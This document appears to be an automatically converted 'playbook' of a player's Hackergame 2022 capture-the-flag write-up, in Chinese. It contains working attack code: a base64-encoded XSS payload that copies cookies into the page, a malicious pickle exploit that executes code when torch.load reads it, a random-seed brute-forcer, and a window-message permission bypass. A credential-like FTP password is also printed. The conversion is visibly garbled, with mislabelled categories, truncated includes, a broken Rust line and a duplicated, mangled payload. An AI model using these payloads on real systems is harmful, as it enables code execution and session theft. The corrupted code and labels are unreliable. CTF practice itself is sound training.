# SuperSodaSea 个人题解

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C1D638507C4FE7D3`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/SuperSodaSea/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/SuperSodaSea/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

签到题，不知怎么的模型好像没加载出来……于是直接点了下提交看到 URL 里的 result=???? 直接改了就过了。

## Concept

签到题，不知怎么的模型好像没加载出来……于是直接点了下提交看到 URL 里的 result=???? 直接改了就过了。

## Objective

Reproduce the documented solution for SuperSodaSea 个人题解 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 家目录里的秘密
- HeiLang
- Xcaptcha
- Flag 自动机

## Tools

sqlmap, python, pwntools, gdb, objdump, file, pycryptodome

## Phases

### analysis: 家目录里的秘密

下载压缩包解压后直接搜索 <REDACTED_FLAG>

**Expected:** [flag2]
type = ftp
host = ftp.example.com
user = user
pass = tqqTq4tmQRDZ0sT_leJr7-WtCiHVXSMrVN49dWELPH1uce-5DPiuDtjBUN3EI38zvewgN5JaZqAirNnLlsQ

### analysis: HeiLang

简单的正则查找替换。 Python 代码

```py
import re

regex = re.compile('a\\[(.+)\\] = (\d+)')

with open('getflag.hei.py') as file:
    for line in file:
        line = line.rstrip()
        match = regex.match(line)
        if match is None:
            print(line)
        else:
            for x in match[1].split('|'):
                print(f'a[{ x.strip() }] = { match[2] }')
```

### analysis: Xcaptcha

写了一小段 JavaScript 代码，粘贴到浏览器控制台里，刷新页面后并迅速按下回车执行就搞定了。 JavaScript 代码

```js
let i = 1;
for(const match of document.body.innerHTML.matchAll(/(\d+)\+(\d+)/g)) {
    document.getElementById(`captcha${i}`).value =
        `${BigInt(match[1]) + BigInt(match[2])}`;
    ++i;
}
document.getElementById('submit').click();
```

### flag_recovery: Flag 自动机

一上来直接写了个代码向那个到处乱动的按钮发送 WM_LBUTTONDOWN，结果只弹出来一个提示没有权限的窗口，于是只能先逆向了。丢进 IDA 里查找和 MessageBox 相关的逻辑，发现在窗口消息处理函数的 WM_COMMAND 里判断 lParam != 0x1BF52 就会弹出对话框提示没有权限，所以改成直接给窗口发个 lParam == 0x1BF52 的 WM_COMMAND 就搞定了。 题外话：比赛结束看到官方 Writeup 才发现 0x1BF52 == 114514…… C 代码

```c
#include 

int main() {
    HWND hwnd = FindWindowW(nullptr, L"flag 自动机");
    if(!hwnd) return 1;
    SendMessage(hwnd, WM_COMMAND, 3, 0x1BF52);
}
```

### analysis: 微积分计算小练习

首先看一眼服务器代码： 也就是说要构造请求在服务器段执行代码，获取 cookie 并将它放到 greeting 或者 score 里就行了。 微积分题看都不看，直接全填 0 然后提交。查看分享页面的源码发现有这样两行脚本： 既然这样只要在 result 的 username 里构造攻击就能获取到 Flag 了。当然直接 是不会执行的，需要用经典的 来执行代码。 JavaScript 代码

```py
driver.execute_script(f'document.cookie="flag={FLAG}"')
# ...
greeting = driver.execute_script(f"return document.querySelector('#greeting').textContent")
score = driver.execute_script(f"return document.querySelector('#score').textContent")
```

### analysis: 微积分计算小练习 (command 2)

首先看一眼服务器代码： 也就是说要构造请求在服务器段执行代码，获取 cookie 并将它放到 greeting 或者 score 里就行了。 微积分题看都不看，直接全填 0 然后提交。查看分享页面的源码发现有这样两行脚本： 既然这样只要在 result 的 username 里构造攻击就能获取到 Flag 了。当然直接 是不会执行的，需要用经典的 来执行代码。 JavaScript 代码

```js
document.querySelector("#greeting").innerHTML = "您好，" + username + "！";
document.querySelector("#score").innerHTML = "您在练习中获得的分数为 " + score + "/100。";
```

### analysis: 微积分计算小练习 (command 3)

首先看一眼服务器代码： 也就是说要构造请求在服务器段执行代码，获取 cookie 并将它放到 greeting 或者 score 里就行了。 微积分题看都不看，直接全填 0 然后提交。查看分享页面的源码发现有这样两行脚本： 既然这样只要在 result 的 username 里构造攻击就能获取到 Flag 了。当然直接 是不会执行的，需要用经典的 来执行代码。 JavaScript 代码

```js
console.log('http://{target_ip}:10056/share?result=' + btoa(':0')))console.log('http://{target_ip}:10056/share?result=' + btoa(':0'))
// http://{target_ip}:10056/share?result=PGltZyBzcmM9IiIgb25lcnJvcj0iZG9jdW1lbnQucXVlcnlTZWxlY3RvcignI2dyZWV0aW5nJykudGV4dENvbnRlbnQgPSBkb2N1bWVudC5jb29raWUiPjwvaW1nPjow
```

### analysis: 杯窗鹅影

第一问试了一下发现可以直接读 ../flag1 这个文件。第二问试了半天发现可以 CreateProcess 执行 \\?\unix\readflag 这个路径下的文件。 C 代码 flag1 flag2

```c
#include 

int main() {
    FILE* file = fopen("../flag1", "r");
    if(!file) {
        puts("Failed to open file!");
        return 1;
    }
    
    char buffer[1024];
    fscanf(file, "%s", buffer);
    fclose(file);
    
    puts(buffer);
}
```

### analysis: 杯窗鹅影 (command 2)

第一问试了一下发现可以直接读 ../flag1 这个文件。第二问试了半天发现可以 CreateProcess 执行 \\?\unix\readflag 这个路径下的文件。 C 代码 flag1 flag2

```c
#include 
#include 

int main(int argc, char** argv) {
    STARTUPINFOA si = { sizeof(STARTUPINFO) };
    PROCESS_INFORMATION pi;
    char commandLine[1024] = "\\\\?\\unix\\readflag";
    if(!CreateProcessA(NULL, commandLine, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        printf("CreateProcessA failed %d\n", (int)GetLastError());
        return 1;
    }
}
```

### analysis: 蒙特卡罗轮盘赌

看源码发现随机种子用的 srand((unsigned)time(0) + clock())，于是想到 Codeforces 上 Hack 常用的方法：以当前时间点附近的一系列种子生成随机序列，总有一个能碰上的。因为最多错两个，所以前两次随便输入来获取随机种子，找到序列后输入后三个即可。 C++ 代码

```c++
#include 
#include 
#include 
#include 
#include 

#include 
#include 
#include 

double rand01() {
    return (double)std::rand() / RAND_MAX;
}

std::array get(std::uint32_t seed) {
    std::array result;
    std::srand(seed);
    for(int i = 0; i < 5; ++i) {
        int M = 0;
        int N = 400000;
        for (int j = 0; j < N; j++) {
            double x = rand01();
            double y = rand01();
            if (x*x + y*y < 1) M++;
        }
        double pi = (double)M / N * 4;
        result[i] = std::round(pi * 1e5);
    }
    return result;
}

int main() {
    int s1, s2;
    std::scanf("%d%d", &s1, &s2);
    
    std::uint32_t m = time(0);
    for(std::uint32_t seed = m - 100; ; ++seed) {
        auto data = get(seed);
        if(s1 == data[0] && s2 == data[1]) {
            for(int i = 0; i < 5; ++i)
                std::printf("%d\n", data[i]);
            break;
        }
    }
    
    return 0;
}
```

### analysis: 二次元神经网络

最开始以为是要手动构造神经网络的权值，但这道题标的是 web，研究了一下网络后发现最后一层 Linear 输入只有 8 个参数，而输出有 10 张图，直接构造应该是不太可能的。于是开始考虑是不是 pt 文件本身存在漏洞。 找到 torch.load 的文档 发现 WARNING 赫然在目： torch.load() unless weights_only parameter is set to True, uses pickle module implicitly, which is known to be insecure. It is possible to construct malicious pickle data which will execute arbitrary code during unpickling. Never load data that could have come from an untrusted source in an unsafe mode, or that could have been tampered with. Only load

```python
import base64
import io
import json

import matplotlib.image
import torch

if __name__ == '__main__':
    pixels_10 = torch.load('dataset/pixels_10.pt', map_location = 'cpu')
    images = []
    for i in range(10):
        outIO = io.BytesIO()
        matplotlib.image.imsave(outIO, pixels_10[i].numpy(), format = 'png')
        images.append(base64.b64encode(outIO.getvalue()).decode())
    
    with open('output/images.json', 'w') as file:
        json.dump({ 'gen_imgs_b64': images }, file)
    
    with open('output/images.json', 'r') as file:
        data = file.read()
    
    class Hack(object):
        def __reduce__(self):
            return exec, (f'import os\nopen(\'/tmp/result.json\', \'w\').write(\'{data}\')\nos._exit()', )
    
    pt = {}
    pt['hack'] = Hack()
    torch.save(pt, 'Hack.pt')
```

### analysis: 惜字如金

PARTIAL UNSOLVE 第一问为了速度快一点试着用 Rust 写枚举了，但没想到可能性竟然意外的少，早知道直接 Python 了 :( 第二问是真没想法，题解的 Coppersmith 方法也根本没听说过，以后还得多学习一个。 Rust 代码

```rust
use std::str::from_utf8;

use sha2::{Digest, Sha384};

fn sha384(data: &[u8]) -> [u8; 96] {
    let mut hasher = Sha384::new();
    hasher.update(data);
    let mut result = [0u8; 96];
    hex::encode_to_slice(hasher.finalize(), &mut result).unwrap();
    result
}

fn issub(a: &[u8], b: &[u8]) -> bool {
    let mut p = 0;
    for x in a {
        if *x == b[p] {
            p += 1;
            if p == b.len() { return true; }
        }
    }
    false
}

const SECRET: <REDACTED_SECRET> = b"ustc.edu.cn";
const DIGEST: &[u8] = b"ec18f9dbc4aba825c7d4f9c726db1cb0d0babf47fa170f33d53bc62074271866a4e4d1325dc27f644fdad";
const LEN: usize = 39;

fn check(data: &mut [u8]) -> bool {
    let hash = sha384(data);
    let result = issub(&hash, DIGEST);
    if result {
        let s = from_utf8(&data).unwrap();
        let t = from_utf8(&hash).unwrap();
        println!("Found: sha384({s}) = {t}");
    }
    result
}

fn isa(x: u8) -> bool {
    x == b'a' || x == b'e' || x == b'i' || x == b'o' || x == b'u'
}
fn isb(x: u8) -> bool {
    x >= b'a' && x  bool {
    isb(x) && !isa(x)
}

fn dfs(data: &mut [u8], p: usize, q: usize) -> bool {
    // 这里偷了个懒，假设输入中最后一个字符是辅音了
    if p == SECRET.len() - 1 {
        for i in q .. LEN { data[i] = SECRET[p]; }
        if check(data) { return true; }
        if q < data.len() - 1 {
            for c in b"aeiou" {
                data[LEN - 1] = *c;
                if check(data) { return true; }
            }
        }
        return false;
    }
    let x = SECRET[p];
    if isc(x) {
        let mut l = 1;
        while SECRET.len() - (p + 1) < LEN - (q + l) {
            data[q + l - 1] = x;
            if dfs(data, p + 1, q + l) { return true; }
            if SECRET.len() - (p + 1) < LEN - (q + l + 1) && !isb(SECRET[p + 1]) {
                if SECRET.len() - p < LEN - q {
                    for c in b"aeiou" {
                        data[q + l] = *c;
                        if dfs(data, p + 1, q + l + 1) { return true; }
                    }
                }
            }
            l += 1;
        }
    } else {
        data[q] = x;
        if dfs(data, p + 1, q + 1) { return true; }
    }
    false
}

fn main() {
    let mut data = [0u8; LEN];
    dfs(&mut data, 0, 0);
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/SuperSodaSea/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/SuperSodaSea/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
